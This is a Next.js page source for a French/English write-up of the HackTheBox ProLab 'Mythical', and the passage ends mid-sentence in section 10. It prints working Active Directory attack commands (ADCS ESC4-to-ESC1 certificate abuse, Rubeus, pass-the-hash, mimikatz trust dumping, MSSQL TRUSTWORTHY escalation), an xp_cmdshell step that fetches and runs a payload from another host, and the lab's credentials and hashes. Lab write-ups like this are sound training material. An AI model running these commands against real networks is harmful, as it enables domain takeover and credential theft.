import Image from "next/image";
import Link from "next/link";
import { Terminal, Database, Shield, Key, Lock, Network, Users } from "lucide-react";
import { PageHeader } from "@/components/PageHeader";
import { RevealFlagBlock } from "@/components/RevealFlag";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}>
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

export const metadata = {
  title: "Mythical | Writeup ProLab HTB | 0xbbuddha",
  description:
    "Writeup du ProLab HackTheBox Mythical (Red Team Operator I). C2 Mythic, ESC4->ESC1 avec bypass du Full Enforcement Mode, pivot cross-forest et abus MSSQL TRUSTWORTHY jusqu'à SYSTEM.",
};

export default function WriteupMythicalPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <header className="mb-8 border-b border-border pb-6">
        <div className="flex items-start justify-between gap-6">
          <div className="min-w-0 flex-1">
            <nav className="mb-3 flex flex-wrap items-center gap-1 text-xs text-muted-foreground">
              <Link href="/" className="transition-colors hover:text-foreground">README</Link>
              <span className="text-muted-foreground/40">›</span>
              <Link href="/writeups" className="transition-colors hover:text-foreground">Writeups</Link>
              <span className="text-muted-foreground/40">›</span>
              <span className="text-foreground/70">Mythical</span>
            </nav>
            <p className="mb-2 text-[11px] font-mono tracking-wide text-primary"><T fr={<>Writeup ProLab</>} en={<>ProLab writeup</>} /></p>
            <h1 className="text-2xl font-semibold tracking-tight text-foreground sm:text-3xl">Mythical</h1>
            <p className="mt-3 text-sm leading-7 text-muted-foreground"><T fr={<>
              Petit ProLab orienté red team. On démarre déjà avec un beacon Mythic actif sur un poste interne,
              suite à une campagne de social engineering simulée. Au programme : opérations C2, ADCS (ESC4-&gt;ESC1),
              contournement du Full Enforcement Mode, pivot cross-forest via une clé de confiance et abus MSSQL
              jusqu&apos;à SYSTEM.
            </>} en={<>A small red-team ProLab. We start with a Mythic beacon already active on an internal workstation, after a simulated social engineering campaign. On the menu: C2 operations, ADCS (ESC4-&gt;ESC1), getting around Full Enforcement Mode, a cross-forest pivot through a trust key, and MSSQL abuse up to SYSTEM.</>} /></p>
            <div className="mt-4 flex flex-wrap gap-x-5 gap-y-1">
              {[
                { label: <T fr="Plateforme" en="Platform" />, value: "HackTheBox ProLabs" },
                { label: "Tier", value: "Red Team Operator I" },
                { label: "Domaines", value: "mythical-us.vl / mythical-eu.vl" },
                { label: "Flags", value: "Backup / Certified / Mythical Master" },
                { label: "Date", value: "2026-06-16" },
              ].map((s, i) => (
                <div key={i} className="text-xs text-muted-foreground">
                  <span className="text-muted-foreground/60">{s.label}: </span>
                  <span>{s.value}</span>
                </div>
              ))}
            </div>
          </div>
          <Image
            src="/ic-mythical-overview.png"
            alt="Mythical ProLab"
            width={160}
            height={105}
            className="hidden shrink-0 rounded-xl sm:block"
            priority
          />
        </div>
      </header>

      <article className="mt-8 space-y-10">

        {/* ── 1. CONTEXTE & ACCÈS C2 ───────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            1. Contexte et accès au C2
          </>} en={<><Terminal className="size-5 text-primary" /> 1. Context and access to the C2</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Mythical Inc. interdit toute sortie de données du réseau interne : le red team a donc déployé son
            propre serveur <strong>Mythic C2</strong> à l&apos;intérieur du périmètre. Un employé a exécuté un payload
            simulant une attaque de social engineering réussie, ce qui donne un beacon <strong>Apollo</strong> déjà
            actif sur un poste du domaine <strong>mythical-us.vl</strong>. Le point d&apos;entrée fourni est l&apos;interface
            web Mythic elle-même, pas un shell.
          </>} en={<>Mythical Inc. forbids any data from leaving the internal network, so the red team deployed its own <strong>Mythic C2</strong> server inside the perimeter. An employee ran a payload simulating a successful social engineering attack, which gives an <strong>Apollo</strong> beacon already active on a workstation in the <strong>mythical-us.vl</strong> domain. The entry point provided is the Mythic web interface itself, not a shell.</>} /></p>
          <CodeBlock title={<T fr="Accès initial" en="Initial access" />}>
{`https://10.13.38.32:7443
mythic_admin : wG4jmjNcEcfmzv3QbEcJdSVTDEjCnX`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Une fois loggué, je liste les callbacks via l&apos;API GraphQL de Mythic. Le plus récent (host
            <strong> DC01</strong>, utilisateur <strong>Momo.Ayase</strong>) vient de checker-in. Je le tasque avec
            un simple <code className="rounded bg-muted px-1">whoami</code> pour confirmer la prise de contrôle.
          </>} en={<>Once logged in, I list the callbacks through Mythic&apos;s GraphQL API. The most recent one (host <strong> DC01</strong>, user <strong>Momo.Ayase</strong>) just checked in. I task it with a plain <code className="rounded bg-muted px-1">whoami</code> to confirm I have control.</>} /></p>
          <CodeBlock title="GraphQL : callbacks actifs">
{`query { callback { id agent_callback_id host user ip os last_checkin } }

→ id 18, host DC01, user MYTHICAL-US\\Momo.Ayase, agent Apollo`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (whoami)" en="Output (whoami)" />} result>
{`whoami: success
Local Identity: MYTHICAL-US\\Momo.Ayase
Impersonation Identity: MYTHICAL-US\\Momo.Ayase`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Pour piloter le C2 plus efficacement que des appels GraphQL bruts, j&apos;utilise <strong>mythic-cli</strong>
            (client tiers en ligne de commande) une fois la configuration pointée sur le serveur du lab.
          </>} en={<>To drive the C2 more efficiently than with raw GraphQL calls, I use <strong>mythic-cli</strong> (a third-party command-line client) once its config points at the lab&apos;s server.</>} /></p>
          <CodeBlock title="Configuration mythic-cli">
{`mythic-cli config-set --server "https://10.13.38.32:7443/" --no-verify-ssl
mythic-cli login -u mythic_admin --password 'wG4jmjNcEcfmzv3QbEcJdSVTDEjCnX'`}
          </CodeBlock>
        </section>

        {/* ── 2. BUTIN DÉJÀ EN PLACE ───────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            2. Énumération AD, partage rsync et flag Backup
          </>} en={<><Database className="size-5 text-primary" /> 2. AD enumeration, an rsync share and the Backup flag</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Premier réflexe sur un beacon AD : charger <strong>SharpHound</strong> en mémoire via
            <code className="rounded bg-muted px-1 mx-1">register_assembly</code> puis l&apos;exécuter avec
            <code className="rounded bg-muted px-1 mx-1">execute_assembly</code> pour cartographier le domaine
            sans toucher le disque.
          </>} en={<>First move on an AD beacon: load <strong>SharpHound</strong> in memory with <code className="rounded bg-muted px-1 mx-1">register_assembly</code> then run it with <code className="rounded bg-muted px-1 mx-1">execute_assembly</code> to map the domain without touching the disk.</>} /></p>
          <CodeBlock title={<T fr="Collecte BloodHound en mémoire" en="BloodHound collection in memory" />}>
{`register_assembly SharpHound.exe
execute_assembly SharpHound.exe -c All`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            En fouillant la machine en parallèle, je tombe sur une installation <strong>cwrsync</strong> dans
            <code className="rounded bg-muted px-1 mx-1">C:\_admin\cwrsync\bin</code>, configurée pour parler à
            un serveur rsync interne sans authentification. Je liste le module exposé puis je synchronise tout
            son contenu en local.
          </>} en={<>Digging through the machine in parallel, I find a <strong>cwrsync</strong> install in <code className="rounded bg-muted px-1 mx-1">C:\_admin\cwrsync\bin</code>, set up to talk to an internal rsync server without authentication. I list the exposed module then sync all of its contents locally.</>} /></p>
          <CodeBlock title={<T fr="Énumération du module rsync exposé" en="Enumerating the exposed rsync module" />}>
{`rsync.exe --list-only rsync://192.168.25.1`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`drwxr-xr-x          4,096 2026/06/10 09:12:01 .
-rw-r--r--         48,221 2026/06/10 09:12:01 20251212_BloodHound.zip
-rw-r--r--          2,184 2026/06/10 09:12:01 it.kdbx
→ module "mythical" accessible en lecture, sans credentials`}
          </CodeBlock>
          <CodeBlock title={<T fr="Synchronisation complète du module" en="Full sync of the module" />}>
{`rsync -av rsync://192.168.25.1/mythical C:\\bl4ckarch`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Le coffre <strong>it.kdbx</strong> récupéré est en format KeePass 4 :
            <code className="rounded bg-muted px-1 mx-1">keepass2john</code> ne gère pas ce format, il faut
            <strong> keepass4brute</strong>.
          </>} en={<>The <strong>it.kdbx</strong> vault I got is in KeePass 4 format: <code className="rounded bg-muted px-1 mx-1">keepass2john</code> doesn&apos;t handle it, you need <strong> keepass4brute</strong>.</>} /></p>
          <CodeBlock title={<T fr="Crack du coffre KeePass" en="Cracking the KeePass vault" />}>
{`keepass4brute it.kdbx ~/Downloads/rockyou.txt`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[+] Password found for it.kdbx
→ credentials du compte domjoin extraites du coffre, ainsi que le premier flag du lab`}
          </CodeBlock>
          <RevealFlagBlock title="Flag : Backup" result>
{`REDACTED`}
          </RevealFlagBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Premier butin engrangé : creds <strong>domjoin</strong> + outillage <strong>StandIn</strong>,
            <strong> Certify</strong> et <strong>Rubeus</strong> déjà uploadés sur la cible. Je repars de là pour
            enchaîner sur l&apos;ADCS.
          </>} en={<>First loot in the bag: <strong>domjoin</strong> creds + the <strong>StandIn</strong>, <strong> Certify</strong> and <strong>Rubeus</strong> tools already uploaded on the target. I carry on from there into ADCS.</>} /></p>
        </section>

        {/* ── 3. ESC4 → ESC1 ────────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            3. ADCS : ESC4 sur le template Machine, conversion en ESC1
          </>} en={<><Shield className="size-5 text-primary" /> 3. ADCS: ESC4 on the Machine template, turned into ESC1</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            <strong>Certify.exe find /vulnerable</strong> pointe le template <strong>Machine</strong> comme
            vulnérable à <strong>ESC4</strong> : domjoin a des droits d&apos;écriture sur ses ACLs. J&apos;utilise
            <strong> StandIn</strong> pour impersonner domjoin puis reconfigurer le template afin d&apos;activer
            <code className="rounded bg-muted px-1 mx-1">ENROLLEE_SUPPLIES_SUBJECT</code> (le client peut choisir le
            SAN du certificat) et d&apos;ouvrir l&apos;enrollment à <strong>Domain Users</strong>. Le template devient
            alors exploitable comme un <strong>ESC1</strong> classique.
          </>} en={<><strong>Certify.exe find /vulnerable</strong> flags the <strong>Machine</strong> template as vulnerable to <strong>ESC4</strong>: domjoin has write rights on its ACLs. I use <strong> StandIn</strong> to impersonate domjoin and reconfigure the template to enable <code className="rounded bg-muted px-1 mx-1">ENROLLEE_SUPPLIES_SUBJECT</code> (the client can choose the certificate&apos;s SAN) and open enrollment to <strong>Domain Users</strong>. The template can then be abused like a classic <strong>ESC1</strong>.</>} /></p>
          <CodeBlock title={<T fr="Détection" en="Detection" />}>
{`Certify.exe find /vulnerable`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (extrait)" en="Output (excerpt)" />} result>
{`[!] Vulnerable Certificates Templates :
    CA Name                : dc01.mythical-us.vl\\mythical-us-DC01-CA
    Template Name           : Machine
    [!] Vulnerable ACL      : ESC4 (WriteOwner / WriteDacl for domjoin)`}
          </CodeBlock>
          <CodeBlock title={<T fr="Reconfiguration du template (ESC4 → ESC1)" en="Reconfiguring the template (ESC4 → ESC1)" />}>
{`StandIn.exe --ADCS --filter Machine --ess --add
StandIn.exe --ADCS --filter Machine --enroll --add`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Une fois le template modifié, je demande un certificat avec un <strong>altname</strong> usurpant
            Administrator.
          </>} en={<>Once the template is changed, I request a certificate with an <strong>altname</strong> spoofing Administrator.</>} /></p>
          <CodeBlock title={<T fr="Requête de certificat" en="Certificate request" />}>
{`Certify.exe request /ca:dc01.mythical-us.vl\\mythical-us-DC01-CA /template:Machine /altname:administrator@mythical-us.vl`}
          </CodeBlock>
        </section>

        {/* ── 4. BYPASS FULL ENFORCEMENT MODE ──────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Lock className="size-5 text-primary" />
            4. KDC_ERR_CERTIFICATE_MISMATCH : contourner le Full Enforcement Mode
          </>} en={<><Lock className="size-5 text-primary" /> 4. KDC_ERR_CERTIFICATE_MISMATCH: getting around Full Enforcement Mode</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Avec ce premier certificat, <strong>Rubeus asktgt</strong> échoue systématiquement avec
            <code className="rounded bg-muted px-1 mx-1">KDC_ERR_CERTIFICATE_MISMATCH</code>. Symptôme classique du
            <strong> Full Enforcement Mode</strong> (KB5014754) : depuis le durcissement du strong certificate
            mapping, le KDC rejette tout certificat PKINIT qui usurpe une autre identité (SAN=Administrator) s&apos;il
            ne porte pas l&apos;extension de sécurité SID (OID <code className="rounded bg-muted px-1">1.3.6.1.4.1.311.25.2</code>).
            Je vérifie la valeur de registre pour confirmer le diagnostic.
          </>} en={<>With this first certificate, <strong>Rubeus asktgt</strong> keeps failing with <code className="rounded bg-muted px-1 mx-1">KDC_ERR_CERTIFICATE_MISMATCH</code>. A classic symptom of <strong> Full Enforcement Mode</strong> (KB5014754): since strong certificate mapping was hardened, the KDC rejects any PKINIT certificate that spoofs another identity (SAN=Administrator) unless it carries the SID security extension (OID <code className="rounded bg-muted px-1">1.3.6.1.4.1.311.25.2</code>). I check the registry value to confirm.</>} /></p>
          <CodeBlock title={<T fr="Vérification du mode d'enforcement" en="Checking the enforcement mode" />}>
{`(Get-ItemProperty -Path "HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Kdc" -Name StrongCertificateBindingEnforcement -ErrorAction SilentlyContinue).StrongCertificateBindingEnforcement`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`StrongCertificateBindingEnforcement : 2  (Full Enforcement)
Build : 20348.3692 (Windows Server 2022, à jour)`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            La version de <strong>Certify.exe</strong> présente sur la cible ne sait pas injecter cette extension.
            Il faut un build récent (fork GhostPack ou équivalent) qui supporte le flag <code className="rounded bg-muted px-1">/sid:</code>
            sur la commande <code className="rounded bg-muted px-1">request</code>. En attendant qu&apos;il soit déposé
            sur la machine, je récupère le SID d&apos;Administrator par une requête LDAP directe.
          </>} en={<>The <strong>Certify.exe</strong> build on the target can&apos;t add that extension. You need a recent build (a GhostPack fork or similar) that supports the <code className="rounded bg-muted px-1">/sid:</code> flag on the <code className="rounded bg-muted px-1">request</code> command. While waiting for it to land on the machine, I get Administrator&apos;s SID with a direct LDAP query.</>} /></p>
          <CodeBlock title={<T fr="Récupération du SID Administrator" en="Getting Administrator&apos;s SID" />}>
{`$de = New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Administrator,CN=Users,DC=mythical-us,DC=vl")
(New-Object System.Security.Principal.SecurityIdentifier($de.Properties["objectSid"].Value, 0)).Value`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`S-1-5-21-614429729-4048209472-3755682007-500`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Une fois le bon binaire en place, je relance la requête en injectant l&apos;extension SID manuellement
            dans la CSR.
          </>} en={<>Once the right binary is in place, I rerun the request and add the SID extension to the CSR by hand.</>} /></p>
          <CodeBlock title={<T fr="Requête avec extension SID" en="Request with the SID extension" />}>
{`Certify.exe request /ca:dc01.mythical-us.vl\\mythical-us-DC01-CA /template:Machine /altname:administrator@mythical-us.vl /sid:S-1-5-21-614429729-4048209472-3755682007-500`}
          </CodeBlock>
          <CodeBlock title={<T fr="Vérification de l'extension dans le certificat émis" en="Checking the extension in the issued certificate" />} result>
{`X509v3 extensions:
    1.3.6.1.4.1.311.25.2 (Microsoft NTDS CA Security Extension)
        SidExtension : S-1-5-21-614429729-4048209472-3755682007-500`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Conversion en PFX, upload sur la cible, puis nouvelle tentative Rubeus, cette fois avec
            <code className="rounded bg-muted px-1 mx-1">/getcredentials</code> pour extraire directement le hash NTLM
            après l&apos;échange PKINIT.
          </>} en={<>Convert to PFX, upload to the target, then another Rubeus attempt, this time with <code className="rounded bg-muted px-1 mx-1">/getcredentials</code> to pull the NTLM hash right after the PKINIT exchange.</>} /></p>
          <CodeBlock title={<T fr="Demande de TGT + extraction du hash NTLM" en="TGT request + NTLM hash extraction" />}>
{`Rubeus.exe asktgt /user:Administrator /certificate:C:\\Users\\Momo.Ayase\\cert.pfx /ptt /nowrap /getcredentials`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[+] TGT request successful!
[*] base64(ticket.kirbi) injected (ptt)
[*] NTLM           : C583EF48C5ED66C727AECB6FAB87AC12`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            La chaîne <strong>ESC4→ESC1</strong> avec extension SID fonctionne : le Full Enforcement Mode est
            contourné, j&apos;ai le hash NTLM d&apos;Administrator et un TGT injecté dans le cache Kerberos courant.
          </>} en={<>The <strong>ESC4→ESC1</strong> chain with the SID extension works: Full Enforcement Mode is bypassed, I have Administrator&apos;s NTLM hash and a TGT injected into the current Kerberos cache.</>} /></p>
        </section>

        {/* ── 5. SYSTEM DC01 ────────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Network className="size-5 text-primary" />
            5. SYSTEM sur DC01 via pass-the-hash loopback et flag Certified
          </>} en={<><Network className="size-5 text-primary" /> 5. SYSTEM on DC01 through loopback pass-the-hash and the Certified flag</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Le module <strong>pth</strong> natif d&apos;Apollo échoue (accès LSASS refusé, le process courant
            n&apos;est pas élevé). Plutôt que de m&apos;acharner sur l&apos;injection locale, j&apos;utilise le hash NTLM pour
            un mouvement latéral réseau via <strong>Invoke-SMBExec</strong> (toolkit Invoke-TheHash de Kevin
            Robertson), ciblé en loopback sur 127.0.0.1 pour créer un service distant qui s&apos;exécute en SYSTEM.
          </>} en={<>Apollo&apos;s native <strong>pth</strong> module fails (LSASS access denied, the current process isn&apos;t elevated). Rather than keep fighting local injection, I use the NTLM hash for network lateral movement with <strong>Invoke-SMBExec</strong> (Kevin Robertson&apos;s Invoke-TheHash toolkit), aimed at 127.0.0.1 on loopback to create a remote service that runs as SYSTEM.</>} /></p>
          <CodeBlock title={<T fr="Import du module" en="Importing the module" />}>
{`powershell_import Invoke-SMBExec.ps1`}
          </CodeBlock>
          <CodeBlock title={<T fr="Exécution" en="Execution" />}>
{`Invoke-SMBExec -Target 127.0.0.1 -Domain mythical-us.vl -Username administrator -Hash C583EF48C5ED66C727AECB6FAB87AC12 -Command "C:\\programdata\\google\\update.exe"`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (nouveau callback)" en="Output (new callback)" />} result>
{`[+] callback id=19, host=DC01, integrity_level=4 (SYSTEM)
Local Identity: NT AUTHORITY\\SYSTEM`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            SYSTEM sur le premier contrôleur de domaine via la chaîne ESC4→ESC1, c&apos;est le deuxième flag du
            lab qui tombe : <strong>Certified</strong>, lisible sur le bureau de ce callback.
          </>} en={<>SYSTEM on the first domain controller through the ESC4→ESC1 chain: that&apos;s the lab&apos;s second flag, <strong>Certified</strong>, readable on this callback&apos;s desktop.</>} /></p>
          <RevealFlagBlock title="Flag : Certified" result>
{`REDACTED`}
          </RevealFlagBlock>
        </section>

        {/* ── 6. CLÉ DE CONFIANCE ──────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            6. Extraction de la clé de confiance inter-domaine
          </>} en={<><Key className="size-5 text-primary" /> 6. Extracting the inter-domain trust key</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Le scénario implique un second domaine, <strong>mythical-eu.vl</strong>. Depuis SYSTEM sur DC01,
            <strong> mimikatz</strong> permet de dumper la relation de confiance entre les deux forêts.
          </>} en={<>The scenario involves a second domain, <strong>mythical-eu.vl</strong>. From SYSTEM on DC01, <strong> mimikatz</strong> can dump the trust relationship between the two forests.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`mimikatz.exe "lsadump::trust /patch" exit`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[domain] mythical-eu.vl
[direction] outbound | inbound
[type] WINDOWS_ACTIVE_DIRECTORY
* [in] e98143ec508822a15e3a41742b7a6cba (RC4)
* [out] ...

→ mythical-eu.vl trust mythical-us.vl (confiance unidirectionnelle)`}
          </CodeBlock>
        </section>

        {/* ── 7. PIVOT CROSS-DOMAIN ────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Users className="size-5 text-primary" />
            7. Pivot cross-domain vers mythical-eu.vl
          </>} en={<><Users className="size-5 text-primary" /> 7. Cross-domain pivot to mythical-eu.vl</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Avec la clé RC4 de la confiance, je demande un TGT inter-royaume pour le compte de confiance du
            domaine et l&apos;injecte directement dans le cache Kerberos.
          </>} en={<>With the trust&apos;s RC4 key, I request an inter-realm TGT for the domain&apos;s trust account and inject it straight into the Kerberos cache.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`Rubeus.exe asktgt /user:mythical-us$ /domain:mythical-eu.vl /rc4:e98143ec508822a15e3a41742b7a6cba /nowrap /ptt`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[+] TGT request successful!
[*] base64(ticket.kirbi) injected (ptt)
ServiceName : krbtgt/mythical-eu.vl`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Ce ticket suffit pour énumérer le domaine distant via LDAP. <strong>Get-ADUser</strong> contre
            <code className="rounded bg-muted px-1 mx-1">dc02.mythical-eu.vl</code> liste les comptes intéressants.
          </>} en={<>That ticket is enough to enumerate the remote domain over LDAP. <strong>Get-ADUser</strong> against <code className="rounded bg-muted px-1 mx-1">dc02.mythical-eu.vl</code> lists the interesting accounts.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`Get-ADUser -Filter * -Server dc02.mythical-eu.vl | Select-Object SamAccountName | Format-Table -AutoSize`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (extrait)" en="Output (excerpt)" />} result>
{`svc_ldap
svc_sql
root`}
          </CodeBlock>
        </section>

        {/* ── 8. CREDENTIALS HARDCODÉES ────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            8. Credentials hardcodées dans un binaire partagé
          </>} en={<><Key className="size-5 text-primary" /> 8. Credentials hardcoded in a shared binary</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Un <code className="rounded bg-muted px-1">net view</code> contre DC02 révèle un partage
            <strong> dev</strong> qui contient <code className="rounded bg-muted px-1">getusers.exe</code>, un
            petit outil interne. Je le copie localement puis le décompile avec <strong>monodis</strong> pour
            inspecter l&apos;IL.
          </>} en={<>A <code className="rounded bg-muted px-1">net view</code> against DC02 shows a <strong> dev</strong> share holding <code className="rounded bg-muted px-1">getusers.exe</code>, a small internal tool. I copy it locally and decompile it with <strong>monodis</strong> to look at the IL.</>} /></p>
          <CodeBlock title={<T fr="Découverte et récupération du binaire" en="Finding and fetching the binary" />}>
{`net view \\\\dc02.mythical-eu.vl
dir \\\\dc02.mythical-eu.vl\\dev
copy \\\\dc02.mythical-eu.vl\\dev\\getusers.exe C:\\Windows\\Temp\\getusers.exe`}
          </CodeBlock>
          <CodeBlock title={<T fr="Décompilation et recherche de credentials" en="Decompiling and looking for credentials" />}>
{`monodis --output=getusers.il getusers.exe
grep -A5 'ldstr "LDAP' getusers.il`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`ldstr "LDAP://dc02.mythical-eu.vl"
ldstr "svc_ldap"
ldstr "osaRXWkDf2y5SGh5"`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Mot de passe en clair dans le code pour <strong>svc_ldap</strong>. Comme souvent dans ce genre de
            scénario, le compte de service SQL réutilise le même mot de passe. Je le confirme en forgeant un
            nouveau token.
          </>} en={<>A cleartext password in the code for <strong>svc_ldap</strong>. As often in this kind of scenario, the SQL service account reuses the same password. I confirm it by forging a new token.</>} /></p>
          <CodeBlock title={<T fr="Vérification (make_token)" en="Check (make_token)" />}>
{`make_token mythical-eu\\svc_sql osaRXWkDf2y5SGh5`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`Successfully impersonated NT AUTHORITY\\SYSTEM
Impersonation Identity: mythical-eu\\svc_sql`}
          </CodeBlock>
        </section>

        {/* ── 9. ABUS MSSQL TRUSTWORTHY ────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            9. Abus MSSQL : msdb TRUSTWORTHY vers sysadmin
          </>} en={<><Database className="size-5 text-primary" /> 9. MSSQL abuse: msdb TRUSTWORTHY to sysadmin</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            <strong>svc_sql</strong> n&apos;est pas sysadmin sur l&apos;instance, mais c&apos;est
            <strong> db_owner</strong> sur <strong>msdb</strong>, et cette base a le bit <strong>TRUSTWORTHY</strong>
            activé. C&apos;est la combinaison classique pour s&apos;auto-promouvoir sysadmin via une procédure stockée
            créée avec <code className="rounded bg-muted px-1">EXECUTE AS OWNER</code>.
          </>} en={<><strong>svc_sql</strong> isn&apos;t sysadmin on the instance, but it is <strong> db_owner</strong> on <strong>msdb</strong>, and that database has the <strong>TRUSTWORTHY</strong> bit set. That&apos;s the classic combination to promote yourself to sysadmin with a stored procedure created <code className="rounded bg-muted px-1">EXECUTE AS OWNER</code>.</>} /></p>
          <CodeBlock title={<T fr="Vérification des droits" en="Checking the rights" />}>
{`SELECT is_srvrolemember('sysadmin');                          -- 0
SELECT is_member('db_owner') FROM msdb..sysusers;              -- 1
SELECT is_trustworthy_on FROM sys.databases WHERE name='msdb'; -- 1`}
          </CodeBlock>
          <CodeBlock title={<T fr="Élévation vers sysadmin" en="Escalating to sysadmin" />}>
{`USE msdb;
CREATE PROCEDURE sp_privesc WITH EXECUTE AS OWNER AS
EXEC sp_addsrvrolemember 'MYTHICAL-EU\\svc_sql', 'sysadmin';
EXEC sp_privesc;`}
          </CodeBlock>
          <CodeBlock title="Activation xp_cmdshell" result>
{`EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

→ sysadmin confirmé, xp_cmdshell opérationnel (nt service\\mssql$sqlexpress)`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Je prépare la livraison du payload Apollo : un partage SMB sur DC01 héberge le binaire, et
            <code className="rounded bg-muted px-1 mx-1">xp_cmdshell</code> sur DC02 le copie puis l&apos;exécute via
            un chemin UNC.
          </>} en={<>I set up delivery of the Apollo payload: an SMB share on DC01 hosts the binary, and <code className="rounded bg-muted px-1 mx-1">xp_cmdshell</code> on DC02 copies it and runs it through a UNC path.</>} /></p>
          <CodeBlock title={<T fr="Livraison via xp_cmdshell" en="Delivery through xp_cmdshell" />}>
{`EXEC master..xp_cmdshell 'copy \\\\dc01.mythical-us.vl\\bl4ckarch\\update.exe C:\\Users\\Public\\update.exe';
EXEC master..xp_cmdshell 'C:\\Users\\Public\\update.exe';`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (nouveau callback DC02)" en="Output (new DC02 callback)" />} result>
{`[+] callback id=20, host=DC02, process=MSSQL$SQLEXPRESS, integrity_level=3 (High)`}
          </CodeBlock>
        </section>

        {/* ── 10. SYSTEM DC02 ──────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            10. SYSTEM sur DC02 : SeImpersonatePrivilege
          </>} en={<><Shield className="size-5 text-primary" /> 10. SYSTEM on DC02: SeImpersonatePrivilege</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Le process MSSQL hérite de <strong>SeImpersonatePrivilege</strong>, exploitable par les classiques
            attaques de type <em>potato</em>. Le module <code className="rounded bg-muted px-1">printspoofer</code>
            natif d&apos;Apollo n&apos;est pas chargé sur cet agent (<code className="rounded bg-muted px-1">Task &apos;printspoofer&apos; not loaded</code>),
            il faut un binaire <strong>PrintSpoofer</strong> compilé à part pour passer la couche EDR du lab et
            spoofer un token SYSTEM via le service spouleur d&apos;impression.
